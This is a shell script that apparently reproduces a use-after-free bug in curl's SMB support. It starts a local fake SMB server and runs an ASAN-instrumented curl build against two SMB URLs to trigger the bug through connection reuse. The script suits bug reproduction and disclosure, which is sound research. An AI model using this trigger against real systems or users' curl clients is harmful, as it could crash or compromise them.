#!/bin/bash
# Run the fake SMB server in background and then trigger the UAF
set -x

# Copy server script
cp /mnt/c/Users/danjw/Documents/Projects/CURL-UAF/fake_smb_server.py /tmp/fake_smb.py

# Kill any existing listeners
pkill -f "python3 /tmp/fake_smb" 2>/dev/null || true

# Start fake SMB server in background
python3 /tmp/fake_smb.py 5445 &
SERVER_PID=$!
sleep 2

# Verify server is listening
ss -tlnp | grep 5445 || echo "WARNING: server not listening"

echo ""
echo "=== Running curl with ASAN ==="
echo ""

# Run curl with two SMB URLs to trigger UAF via connection reuse
ASAN_OPTIONS=detect_leaks=0:halt_on_error=0 \
LD_LIBRARY_PATH=/home/kali/curl/lib/.libs \
/home/kali/curl/src/.libs/curl \
  -v \
  -u guest:guest \
  --connect-timeout 10 \
  --max-time 15 \
  "smb://127.0.0.1:5445/share1/file1" -o /dev/null \
  "smb://127.0.0.1:5445/share2/file2" -o /dev/null \
  2>&1

CURL_EXIT=$?
echo ""
echo "=== curl exit code: $CURL_EXIT ==="
echo ""

# Cleanup
kill $SERVER_PID 2>/dev/null
wait $SERVER_PID 2>/dev/null
echo "=== Done ==="
